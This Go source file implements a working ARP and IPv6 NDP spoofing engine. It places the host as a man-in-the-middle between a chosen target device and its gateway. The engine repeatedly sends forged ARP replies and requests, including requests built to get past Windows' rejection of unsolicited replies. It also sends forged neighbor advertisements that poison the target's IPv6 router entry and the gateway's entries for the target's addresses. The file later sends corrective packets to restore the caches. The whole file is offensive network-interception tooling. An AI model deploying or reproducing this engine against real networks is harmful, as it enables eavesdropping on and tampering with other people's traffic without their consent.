package spoofer

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"log"
	"net"
	"net/netip"
	"strings"
	"sync"
	"time"

	"gonetwatch/internal/arpcap"

	"github.com/google/gopacket/pcap"
)

const (
	// Reject-all BPF filter for the TX-only spoofer handle so the kernel drops
	// RX frames immediately instead of cloning every NIC packet into an unread ring.
	txOnlyBPFFilter  = "less 0"
	txOnlySnapLen    = 64
	txOnlyBufferSize = 64 * 1024

	spoofInterval = 2 * time.Second
	// Android rotates RFC 8981 temporary addresses; bound the learned set and
	// evict least-recently-used entries so a long session stays flat.
	maxTargetIPv6 = 32
	// Rate-limit re-reading interface addresses on off-link misses so a flood
	// of spoofed packets cannot trigger repeated netlink lookups.
	prefixRefreshInterval = 30 * time.Second
)

// interfaceAddrs is a variable so tests can supply synthetic interface prefixes.
var interfaceAddrs = func(interfaceName string) ([]net.Addr, error) {
	iface, err := net.InterfaceByName(interfaceName)
	if err != nil {
		return nil, err
	}
	return iface.Addrs()
}

func parseOnLinkIPv6(addrs []net.Addr) ([]netip.Prefix, map[netip.Addr]struct{}) {
	var prefixes []netip.Prefix
	var hostIP6 map[netip.Addr]struct{}
	for _, a := range addrs {
		p, err := netip.ParsePrefix(a.String())
		if err != nil {
			continue
		}
		addr := p.Addr().WithZone("")
		if !addr.Is6() || addr.Is4In6() {
			continue
		}
		if hostIP6 == nil {
			hostIP6 = make(map[netip.Addr]struct{})
		}
		hostIP6[addr] = struct{}{}
		if addr.IsGlobalUnicast() && p.Bits() > 0 {
			prefixes = append(prefixes, netip.PrefixFrom(addr, p.Bits()).Masked())
		}
	}
	return prefixes, hostIP6
}

func ipToNetipAddr(ip net.IP) (netip.Addr, bool) {
	if ip == nil {
		return netip.Addr{}, false
	}
	addr, ok := netip.AddrFromSlice(ip)
	if !ok {
		return netip.Addr{}, false
	}
	return addr.Unmap().WithZone(""), true
}

func openTXOnlyHandle(interfaceName string) (*pcap.Handle, error) {
	inactive, err := pcap.NewInactiveHandle(interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to create pcap handle: %w", err)
	}
	defer inactive.CleanUp()

	if err := inactive.SetSnapLen(txOnlySnapLen); err != nil {
		return nil, fmt.Errorf("failed to set snaplen: %w", err)
	}
	if err := inactive.SetPromisc(false); err != nil {
		return nil, fmt.Errorf("failed to disable promiscuous mode: %w", err)
	}
	if err := inactive.SetTimeout(pcap.BlockForever); err != nil {
		return nil, fmt.Errorf("failed to set timeout: %w", err)
	}
	if err := inactive.SetBufferSize(txOnlyBufferSize); err != nil {
		return nil, fmt.Errorf("failed to set buffer size: %w", err)
	}

	handle, err := inactive.Activate()
	if err != nil {
		return nil, fmt.Errorf("failed to open pcap handle: %w", err)
	}
	if err := handle.SetBPFFilter(txOnlyBPFFilter); err != nil {
		handle.Close()
		return nil, fmt.Errorf("failed to set tx-only BPF filter: %w", err)
	}
	return handle, nil
}

type packetWriter interface {
	WritePacketData([]byte) error
	Close()
}

var openSpooferHandle = func(interfaceName string) (packetWriter, error) {
	return openTXOnlyHandle(interfaceName)
}

// Engine manages the ARP spoofing lifecycle.
type Engine struct {
	InterfaceName string
	TargetIP      net.IP
	GatewayIP     net.IP
	TargetMAC     net.HardwareAddr
	GatewayMAC    net.HardwareAddr
	GatewayIPv6   net.IP // default router's address (usually fe80::1); nil = IPv4-only
	HostMAC       net.HardwareAddr

	mu                sync.RWMutex // Guards paused, stopped, isRunning, MACs, and learned IPv6 state
	sendMu            sync.Mutex   // Serializes pcap writes against Stop's Close
	wg                sync.WaitGroup
	paused            bool
	stopped           bool
	handle            packetWriter
	stopChan          chan struct{}
	isRunning         bool
	targetIP6         map[netip.Addr]struct{} // global/ULA target addresses poisoned at the gateway
	targetIP6Order    []netip.Addr            // LRU order for targetIP6
	targetLinkLocal   net.IP                  // target's fe80:: address, learned from capture
	ipv6Prefixes      []netip.Prefix          // interface on-link global/ULA IPv6 prefixes
	hostIP6           map[netip.Addr]struct{} // local interface IPv6 addresses (never learned as target)
	lastPrefixRefresh time.Time
}

// NewEngine initializes the spoofing engine by resolving MAC addresses.
func NewEngine(targetIPStr, gatewayIPStr, interfaceName string) (*Engine, error) {
	targetIP := net.ParseIP(targetIPStr)
	gatewayIP := net.ParseIP(gatewayIPStr)
	if targetIP == nil || gatewayIP == nil {
		return nil, fmt.Errorf("invalid IP addresses")
	}

	// Get Host MAC
	iface, err := net.InterfaceByName(interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to get interface: %v", err)
	}
	if !arpcap.IsValidUnicastMAC(iface.HardwareAddr) {
		return nil, fmt.Errorf("interface %s has invalid Ethernet MAC: %v", interfaceName, iface.HardwareAddr)
	}

	// Resolve Target MAC
	fmt.Printf("Resolving Target MAC (%s)...\n", targetIPStr)
	targetMAC, err := GetMAC(targetIPStr, interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to resolve target MAC: %v", err)
	}
	if !arpcap.IsValidUnicastMAC(targetMAC) || bytes.Equal(targetMAC, iface.HardwareAddr) {
		return nil, fmt.Errorf("resolved invalid target MAC: %v", targetMAC)
	}
	fmt.Printf("Target MAC: %s\n", targetMAC)

	// Resolve Gateway MAC
	fmt.Printf("Resolving Gateway MAC (%s)...\n", gatewayIPStr)
	gatewayMAC, err := GetMAC(gatewayIPStr, interfaceName)
	if err != nil {
		return nil, fmt.Errorf("failed to resolve gateway MAC: %v", err)
	}
	if !arpcap.IsValidUnicastMAC(gatewayMAC) || bytes.Equal(gatewayMAC, iface.HardwareAddr) {
		return nil, fmt.Errorf("resolved invalid gateway MAC: %v", gatewayMAC)
	}
	if bytes.Equal(targetMAC, gatewayMAC) {
		return nil, fmt.Errorf("target and gateway resolved to the same MAC (%s)", targetMAC)
	}
	fmt.Printf("Gateway MAC: %s\n", gatewayMAC)

	// IPv6 is strictly additive: if the interface has no IPv6 default route,
	// leave GatewayIPv6 nil and run the proven IPv4 ARP MITM unchanged.
	gatewayIPv6, err := ipv6DefaultGateway(interfaceName)
	if err != nil {
		gatewayIPv6 = nil
	} else {
		fmt.Printf("Gateway IPv6: %s\n", gatewayIPv6)
	}

	var ipv6Prefixes []netip.Prefix
	var hostIP6 map[netip.Addr]struct{}
	if addrs, err := iface.Addrs(); err == nil {
		ipv6Prefixes, hostIP6 = parseOnLinkIPv6(addrs)
	}

	return &Engine{
		InterfaceName:     interfaceName,
		TargetIP:          targetIP,
		GatewayIP:         gatewayIP,
		TargetMAC:         targetMAC,
		GatewayMAC:        gatewayMAC,
		GatewayIPv6:       gatewayIPv6,
		HostMAC:           iface.HardwareAddr,
		stopChan:          make(chan struct{}),
		ipv6Prefixes:      ipv6Prefixes,
		hostIP6:           hostIP6,
		lastPrefixRefresh: time.Now(),
	}, nil
}

// IPv6Active reports whether NDP spoofing is running (a default IPv6 route
// existed on the interface when the engine was created).
func (e *Engine) IPv6Active() bool {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.GatewayIPv6 != nil
}

// TargetIPv6Count returns the number of target global/ULA addresses currently
// poisoned at the gateway.
func (e *Engine) TargetIPv6Count() int {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return len(e.targetIP6)
}

func (e *Engine) isOnLinkIPv6Locked(addr netip.Addr) bool {
	for _, p := range e.ipv6Prefixes {
		if p.Contains(addr) {
			return true
		}
	}
	return false
}

// ObserveTargetIPv6 records an on-link IPv6 address sourced by the target MAC
// and immediately poisons the gateway for it. Link-local addresses are
// remembered so subsequent target-side advertisements can be unicast. Global
// and ULA addresses are accepted only when they belong to one of the
// interface's actual on-link IPv6 prefixes, preventing a LAN peer from spoofing
// the target's MAC to poison the gateway for arbitrary remote victims. It
// reports whether the address was newly learned. Safe for concurrent use.
func (e *Engine) ObserveTargetIPv6(ipStr string) bool {
	addr, err := netip.ParseAddr(strings.TrimSpace(ipStr))
	if err != nil || !addr.Is6() || addr.Is4In6() {
		return false
	}
	addr = addr.WithZone("")
	raw := addr.As16()

	e.mu.Lock()
	if e.GatewayIPv6 == nil || e.stopped {
		e.mu.Unlock()
		return false
	}
	if gwAddr, ok := ipToNetipAddr(e.GatewayIPv6); ok && gwAddr == addr {
		e.mu.Unlock()
		return false
	}
	if _, isSelf := e.hostIP6[addr]; isSelf {
		e.mu.Unlock()
		return false
	}
	if addr.IsLinkLocalUnicast() {
		isNew := e.targetLinkLocal == nil
		e.targetLinkLocal = append(net.IP(nil), raw[:]...)
		e.mu.Unlock()
		if isNew {
			log.Printf("NDP: learned target link-local %s", addr)
		}
		return isNew
	}
	// IsGlobalUnicast also covers ULA (fc00::/7) and excludes multicast.
	if !addr.IsGlobalUnicast() {
		e.mu.Unlock()
		return false
	}
	if !e.isOnLinkIPv6Locked(addr) {
		ifaceName := e.InterfaceName
		shouldRefresh := ifaceName != "" && time.Since(e.lastPrefixRefresh) >= prefixRefreshInterval
		if shouldRefresh {
			e.lastPrefixRefresh = time.Now()
		}
		e.mu.Unlock()
		if !shouldRefresh {
			return false
		}
		addrs, err := interfaceAddrs(ifaceName)
		if err != nil {
			return false
		}
		prefixes, hostIP6 := parseOnLinkIPv6(addrs)
		e.mu.Lock()
		e.ipv6Prefixes = prefixes
		e.hostIP6 = hostIP6
		if e.GatewayIPv6 == nil || e.stopped {
			e.mu.Unlock()
			return false
		}
		if gwAddr, ok := ipToNetipAddr(e.GatewayIPv6); ok && gwAddr == addr {
			e.mu.Unlock()
			return false
		}
		if _, isSelf := e.hostIP6[addr]; isSelf {
			e.mu.Unlock()
			return false
		}
		if !e.isOnLinkIPv6Locked(addr) {
			e.mu.Unlock()
			return false
		}
	}

	if _, ok := e.targetIP6[addr]; ok {
		for i, v := range e.targetIP6Order {
			if v == addr {
				copy(e.targetIP6Order[i:], e.targetIP6Order[i+1:])
				e.targetIP6Order[len(e.targetIP6Order)-1] = addr
				break
			}
		}
		e.mu.Unlock()
		return false
	}
	if e.targetIP6 == nil {
		e.targetIP6 = make(map[netip.Addr]struct{}, maxTargetIPv6)
	}
	var evicted netip.Addr
	if len(e.targetIP6) >= maxTargetIPv6 {
		evicted = e.targetIP6Order[0]
		delete(e.targetIP6, evicted)
		e.targetIP6Order = e.targetIP6Order[1:]
	}
	e.targetIP6[addr] = struct{}{}
	e.targetIP6Order = append(e.targetIP6Order, addr)

	gatewayIPv6 := append(net.IP(nil), e.GatewayIPv6...)
	gatewayMAC := append(net.HardwareAddr(nil), e.GatewayMAC...)
	hostMAC := append(net.HardwareAddr(nil), e.HostMAC...)
	e.mu.Unlock()

	log.Printf("NDP: learning target IPv6 %s", addr)
	if evicted.IsValid() {
		// Restore the evicted address to the real target so its traffic does
		// not stay black-holed after the bounded LRU drops it.
		e.sendGatewayHeal(evicted)
	}
	ip := net.IP(raw[:])
	_ = e.sendNAWithStopCheck(true, hostMAC, gatewayMAC, hostMAC, ip, gatewayIPv6, ip, naFlagSolicited|naFlagOverride)
	return true
}

func (e *Engine) sendNA(ethSrc, dstMAC, tlla net.HardwareAddr, srcIP, dstIP, targetIP net.IP, flags byte) error {
	return e.sendNAWithStopCheck(false, ethSrc, dstMAC, tlla, srcIP, dstIP, targetIP, flags)
}

func (e *Engine) sendNAWithStopCheck(blockAfterStop bool, ethSrc, dstMAC, tlla net.HardwareAddr, srcIP, dstIP, targetIP net.IP, flags byte) error {
	frame, err := buildNAFrame(ethSrc, dstMAC, tlla, srcIP, dstIP, targetIP, flags)
	if err != nil {
		return err
	}
	e.sendMu.Lock()
	defer e.sendMu.Unlock()
	e.mu.RLock()
	handle := e.handle
	stopped := e.stopped
	e.mu.RUnlock()
	if handle == nil || (blockAfterStop && stopped) {
		return nil // not started yet or already stopping; never poison after Stop
	}
	return handle.WritePacketData(frame[:])
}

func (e *Engine) sendGatewayHeal(addr netip.Addr) {
	if !addr.IsValid() {
		return
	}
	e.mu.RLock()
	hostMAC := e.HostMAC
	gatewayIPv6 := e.GatewayIPv6
	gatewayMAC := e.GatewayMAC
	targetMAC := e.TargetMAC
	e.mu.RUnlock()
	if gatewayIPv6 == nil || gatewayMAC == nil || targetMAC == nil || hostMAC == nil {
		return
	}
	raw := addr.As16()
	ip := net.IP(raw[:])
	_ = e.sendNA(hostMAC, gatewayMAC, targetMAC, ip, gatewayIPv6, ip, naFlagSolicited|naFlagOverride)
}

// Start begins the ARP spoofing loop in a background goroutine.
func (e *Engine) Start() error {
	e.mu.RLock()
	alreadyRunning, alreadyStopped := e.isRunning, e.stopped
	e.mu.RUnlock()
	if alreadyRunning {
		return fmt.Errorf("spoofer engine is already running")
	}
	if alreadyStopped {
		return fmt.Errorf("spoofer engine has already been stopped")
	}

	handle, err := openSpooferHandle(e.InterfaceName)
	if err != nil {
		return err
	}

	e.mu.Lock()
	if e.isRunning || e.stopped {
		e.mu.Unlock()
		handle.Close()
		return fmt.Errorf("spoofer engine cannot be started in current state")
	}
	if e.stopChan == nil {
		e.stopChan = make(chan struct{})
	}
	e.handle = handle
	e.isRunning = true
	e.wg.Add(1)
	e.mu.Unlock()
	go e.spoofLoop()
	return nil
}

// Stop halts the spoofing loop, waits for it to exit, and sends corrective
// ARP/NDP packets.
func (e *Engine) Stop() {
	e.mu.Lock()
	if !e.isRunning {
		e.stopped = true
		e.mu.Unlock()
		return
	}
	e.isRunning = false
	e.stopped = true
	close(e.stopChan)
	e.mu.Unlock()

	// Deterministically wait for spoofLoop to exit before the final corrective
	// burst so no late poison frame can follow heal frames.
	e.wg.Wait()

	e.cleanup()

	// Block new writes, then detach and close under the same lock so a late
	// supervisor heal cannot use a freed pcap handle.
	e.sendMu.Lock()
	e.mu.Lock()
	handle := e.handle
	e.handle = nil
	e.mu.Unlock()
	if handle != nil {
		handle.Close()
	}
	e.sendMu.Unlock()
}

func (e *Engine) spoofLoop() {
	defer e.wg.Done()

	// Poison immediately instead of waiting for the first 2s tick.
	if !e.IsPaused() {
		if err := e.sendSpoofPackets(); err != nil {
			log.Printf("Error sending spoof packets: %v", err)
		}
	}

	ticker := time.NewTicker(spoofInterval)
	defer ticker.Stop()

	for {
		select {
		case <-e.stopChan:
			return
		case <-ticker.C:
			if e.IsPaused() {
				continue
			}
			if err := e.sendSpoofPackets(); err != nil {
				log.Printf("Error sending spoof packets: %v", err)
			}
		}
	}
}

// Pause suspends spoof packet emission (e.g. target confirmed offline).
// The loop keeps running so Resume takes effect immediately.
func (e *Engine) Pause() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if !e.paused {
		e.paused = true
		log.Println("Spoofer paused (target offline)")
	}
}

// Resume re-enables spoof packet emission.
func (e *Engine) Resume() {
	e.mu.Lock()
	defer e.mu.Unlock()
	if e.paused {
		e.paused = false
		log.Println("Spoofer resumed (target back online)")
	}
}

// IsPaused reports whether spoof emission is currently suspended.
func (e *Engine) IsPaused() bool {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.paused
}

// UpdateTargetMAC replaces the cached target MAC (e.g. after the target
// reconnects with a different NIC / DHCP lease reuses the IP). IPv6 state is
// per-NIC, so a real change resets the learned link-local/global addresses and
// restores the old addresses at the gateway. Invalid, non-unicast, host, or
// gateway MACs are ignored.
func (e *Engine) UpdateTargetMAC(mac net.HardwareAddr) {
	if !arpcap.IsValidUnicastMAC(mac) {
		return
	}
	macCopy := append(net.HardwareAddr(nil), mac...)

	e.mu.Lock()
	if (len(e.HostMAC) == 6 && bytes.Equal(macCopy, e.HostMAC)) ||
		(len(e.GatewayMAC) == 6 && bytes.Equal(macCopy, e.GatewayMAC)) {
		e.mu.Unlock()
		return
	}
	oldMAC := e.TargetMAC
	changed := oldMAC != nil && !bytes.Equal(oldMAC, macCopy)
	var oldTargets []netip.Addr
	var oldGatewayIPv6 net.IP
	var oldGatewayMAC net.HardwareAddr
	hostMAC := e.HostMAC
	if changed {
		oldTargets = append([]netip.Addr(nil), e.targetIP6Order...)
		oldGatewayIPv6 = e.GatewayIPv6
		oldGatewayMAC = e.GatewayMAC
		e.targetLinkLocal = nil
		e.targetIP6 = nil
		e.targetIP6Order = nil
	}
	e.TargetMAC = macCopy
	e.mu.Unlock()

	if !changed {
		return
	}
	log.Printf("NDP: target MAC changed, resetting learned IPv6 state")
	for _, addr := range oldTargets {
		if !addr.IsValid() || hostMAC == nil || oldGatewayIPv6 == nil || oldGatewayMAC == nil {
			continue
		}
		raw := addr.As16()
		ip := net.IP(raw[:])
		_ = e.sendNA(hostMAC, oldGatewayMAC, oldMAC, ip, oldGatewayIPv6, ip, naFlagSolicited|naFlagOverride)
	}
}

// Snapshot of the cached target MAC (locked read for cross-goroutine use).
func (e *Engine) GetTargetMAC() net.HardwareAddr {
	e.mu.RLock()
	defer e.mu.RUnlock()
	return e.TargetMAC
}

// HealGateway restores the gateway's legitimate ARP mapping for the target
// (cached real TargetMAC -> TargetIP) with a short corrective burst.
// Called once when the target is declared offline so the poisoned gateway
// stops delivering the dead target's downlink to us immediately instead of
// waiting for its ARP entry to age out. No-op when the engine was never
// started (no pcap handle).
func (e *Engine) HealGateway() {
	e.mu.RLock()
	hostMAC := e.HostMAC
	targetMAC := e.TargetMAC
	targetIP := e.TargetIP
	gatewayMAC := e.GatewayMAC
	gatewayIP := e.GatewayIP
	handle := e.handle
	e.mu.RUnlock()

	if handle == nil || hostMAC == nil || targetMAC == nil || gatewayMAC == nil ||
		targetIP == nil || gatewayIP == nil {
		return
	}
	log.Printf("Healing gateway ARP for %s", targetIP)
	for i := 0; i < 3; i++ {
		// Advertise the real target MAC in the ARP payload, but source the
		// frame from HostMAC so it cannot be mistaken for target liveness.
		if err := e.sendARPFrom(hostMAC, targetMAC, targetIP, gatewayMAC, gatewayIP); err != nil {
			log.Printf("Gateway heal failed: %v", err)
			return
		}
		e.healNDP()
		time.Sleep(100 * time.Millisecond)
	}
}

// healNDP restores the legitimate IPv6 neighbor mappings on both sides:
// GatewayIPv6 -> GatewayMAC at the target, and every learned target address ->
// TargetMAC at the gateway. No-op for IPv4-only runs.
func (e *Engine) healNDP() {
	e.mu.RLock()
	hostMAC := e.HostMAC
	gatewayIPv6 := e.GatewayIPv6
	gatewayMAC := e.GatewayMAC
	targetMAC := e.TargetMAC
	targetLinkLocal := e.targetLinkLocal
	targets := append([]netip.Addr(nil), e.targetIP6Order...)
	e.mu.RUnlock()

	if hostMAC == nil || gatewayIPv6 == nil || gatewayMAC == nil || targetMAC == nil {
		return
	}
	dst := ipv6AllNodes
	flags := byte(naFlagRouter | naFlagOverride)
	if targetLinkLocal != nil {
		dst = targetLinkLocal
		flags = naFlagRouter | naFlagSolicited | naFlagOverride
	}
	// TLLA carries the real router MAC while the frame itself is sourced by
	// HostMAC, so the capture filter ignores this corrective burst.
	_ = e.sendNA(hostMAC, targetMAC, gatewayMAC, gatewayIPv6, dst, gatewayIPv6, flags)
	for _, addr := range targets {
		if !addr.IsValid() {
			continue
		}
		raw := addr.As16()
		ip := net.IP(raw[:])
		_ = e.sendNA(hostMAC, gatewayMAC, targetMAC, ip, gatewayIPv6, ip, naFlagSolicited|naFlagOverride)
	}
}

func (e *Engine) sendSpoofPackets() error {
	e.mu.RLock()
	hostMAC := e.HostMAC
	gatewayIP := e.GatewayIP
	targetMAC := e.TargetMAC
	targetIP := e.TargetIP
	gatewayMAC := e.GatewayMAC
	gatewayIPv6 := e.GatewayIPv6
	targetLinkLocal := e.targetLinkLocal
	targets := append([]netip.Addr(nil), e.targetIP6Order...)
	e.mu.RUnlock()

	// Tell Target that WE are the Gateway
	// SrcMAC: Host, SrcIP: Gateway -> DstMAC: Target
	if err := e.sendARP(hostMAC, gatewayIP, targetMAC, targetIP); err != nil {
		return err
	}

	// Tell Gateway that WE are the Target
	// SrcMAC: Host, SrcIP: Target -> DstMAC: Gateway
	if err := e.sendARP(hostMAC, targetIP, gatewayMAC, gatewayIP); err != nil {
		return err
	}

	// Windows ignores unsolicited op=2 replies, so reinforce both poisons with
	// unicast op=1 requests: per RFC 826 a host updates its <SPA,SHA> cache
	// entry from any ARP packet it processes, and TPA = its own IP guarantees
	// the request is processed. THA stays all-zero as requests require. Frames
	// are sourced from HostMAC so the session capture filter ignores them; the
	// target's/gateway's answers to these requests are legitimate capture input.
	// Ask Target about TargetIP while claiming SPA=GatewayIP/SHA=HostMAC.
	if err := e.sendARPFrame(1, hostMAC, hostMAC, gatewayIP, targetMAC, zeroEthMAC, targetIP); err != nil {
		return err
	}
	// Ask Gateway about GatewayIP while claiming SPA=TargetIP/SHA=HostMAC.
	if err := e.sendARPFrame(1, hostMAC, hostMAC, targetIP, gatewayMAC, zeroEthMAC, gatewayIP); err != nil {
		return err
	}

	if gatewayIPv6 == nil {
		return nil
	}

	// Tell Target that WE are the IPv6 gateway. Before its link-local address
	// is known, the multicast destination with L2 unicast keeps Android's
	// default-router entry; afterwards unicast S=1 keeps NUD REACHABLE.
	dst := ipv6AllNodes
	flags := byte(naFlagRouter | naFlagOverride) // 0xA0
	if targetLinkLocal != nil {
		dst = targetLinkLocal
		flags = naFlagRouter | naFlagSolicited | naFlagOverride // 0xE0
	}
	if err := e.sendNA(hostMAC, targetMAC, hostMAC, gatewayIPv6, dst, gatewayIPv6, flags); err != nil {
		return err
	}

	// Tell Gateway that WE are each learned target IPv6 address.
	for _, addr := range targets {
		if !addr.IsValid() {
			continue
		}
		raw := addr.As16()
		ip := net.IP(raw[:])
		if err := e.sendNA(hostMAC, gatewayMAC, hostMAC, ip, gatewayIPv6, ip, naFlagSolicited|naFlagOverride); err != nil {
			return err
		}
	}
	return nil
}

func (e *Engine) cleanup() {
	log.Println("Restoring network (Unspoofing)...")
	e.mu.RLock()
	hostMAC := e.HostMAC
	targetMAC := e.TargetMAC
	gatewayMAC := e.GatewayMAC
	targetIP := e.TargetIP
	gatewayIP := e.GatewayIP
	e.mu.RUnlock()
	// Tell Target the REAL Gateway MAC and restore both IPv6 mappings. Frames
	// are sourced from HostMAC so the capture filter ignores them.
	for i := 0; i < 3; i++ {
		_ = e.sendARPFrom(hostMAC, gatewayMAC, gatewayIP, targetMAC, targetIP)
		_ = e.sendARPFrom(hostMAC, targetMAC, targetIP, gatewayMAC, gatewayIP)
		e.healNDP()
		time.Sleep(100 * time.Millisecond)
	}
}

// buildARPFrame encodes an Ethernet+IPv4 ARP packet into a padded 60-byte
// Ethernet frame with zero heap allocations. The Ethernet source and the ARP
// sender hardware address are the same, which is what poisoning needs.
func buildARPFrame(op uint16, srcMAC net.HardwareAddr, srcIP net.IP, dstMAC, targetMAC net.HardwareAddr, dstIP net.IP) ([60]byte, error) {
	return buildARPFrameFrom(op, srcMAC, srcMAC, srcIP, dstMAC, targetMAC, dstIP)
}

// buildARPFrameFrom allows the Ethernet source and ARP SHA to differ. Healing
// uses this to advertise the real target/gateway MAC in the ARP payload while
// sourcing the frame from HostMAC, so the host's own capture filter ignores it.
func buildARPFrameFrom(op uint16, ethSrc, arpSrcMAC net.HardwareAddr, srcIP net.IP, dstMAC, targetMAC net.HardwareAddr, dstIP net.IP) ([60]byte, error) {
	var frame [60]byte
	sIP := srcIP.To4()
	dIP := dstIP.To4()
	if len(ethSrc) != 6 || len(arpSrcMAC) != 6 || len(dstMAC) != 6 || len(targetMAC) != 6 || sIP == nil || dIP == nil {
		return frame, fmt.Errorf("invalid ARP address lengths")
	}
	if !arpcap.IsValidUnicastMAC(ethSrc) || !arpcap.IsValidUnicastMAC(arpSrcMAC) {
		return frame, fmt.Errorf("invalid non-unicast ARP sender MAC")
	}
	// Ethernet header (14 bytes)
	copy(frame[0:6], dstMAC)
	copy(frame[6:12], ethSrc)
	binary.BigEndian.PutUint16(frame[12:14], 0x0806) // EtherType ARP
	// ARP header (28 bytes)
	binary.BigEndian.PutUint16(frame[14:16], 1)      // Hardware type: Ethernet
	binary.BigEndian.PutUint16(frame[16:18], 0x0800) // Protocol type: IPv4
	frame[18] = 6                                    // Hardware size
	frame[19] = 4                                    // Protocol size
	binary.BigEndian.PutUint16(frame[20:22], op)
	copy(frame[22:28], arpSrcMAC)
	copy(frame[28:32], sIP)
	copy(frame[32:38], targetMAC)
	copy(frame[38:42], dIP)
	// Bytes 42..59 remain zero (60-byte minimum Ethernet frame padding).
	return frame, nil
}

func (e *Engine) sendARP(srcMAC net.HardwareAddr, srcIP net.IP, dstMAC net.HardwareAddr, dstIP net.IP) error {
	return e.sendARPFrom(srcMAC, srcMAC, srcIP, dstMAC, dstIP)
}

// sendARPFrom sends an ARP reply (op=2) whose Ethernet source and ARP SHA may
// differ. Healing paths use it to advertise the real gateway/target MACs.
func (e *Engine) sendARPFrom(ethSrc, arpSrcMAC net.HardwareAddr, srcIP net.IP, dstMAC net.HardwareAddr, dstIP net.IP) error {
	return e.sendARPFrame(2, ethSrc, arpSrcMAC, srcIP, dstMAC, dstMAC, dstIP)
}

// sendARPFrame sends an ARP frame with an explicit op and target hardware
// address (THA). Requests (op=1) carry the all-zero THA; replies (op=2)
// address THA to the destination. The Ethernet source and ARP SHA may differ
// so healing frames can advertise real MACs while sourced from HostMAC.
func (e *Engine) sendARPFrame(op uint16, ethSrc, arpSrcMAC net.HardwareAddr, srcIP net.IP, dstMAC, tha net.HardwareAddr, dstIP net.IP) error {
	frame, err := buildARPFrameFrom(op, ethSrc, arpSrcMAC, srcIP, dstMAC, tha, dstIP)
	if err != nil {
		return err
	}
	e.sendMu.Lock()
	defer e.sendMu.Unlock()
	e.mu.RLock()
	handle := e.handle
	e.mu.RUnlock()
	if handle == nil {
		return nil
	}
	return handle.WritePacketData(frame[:])
}
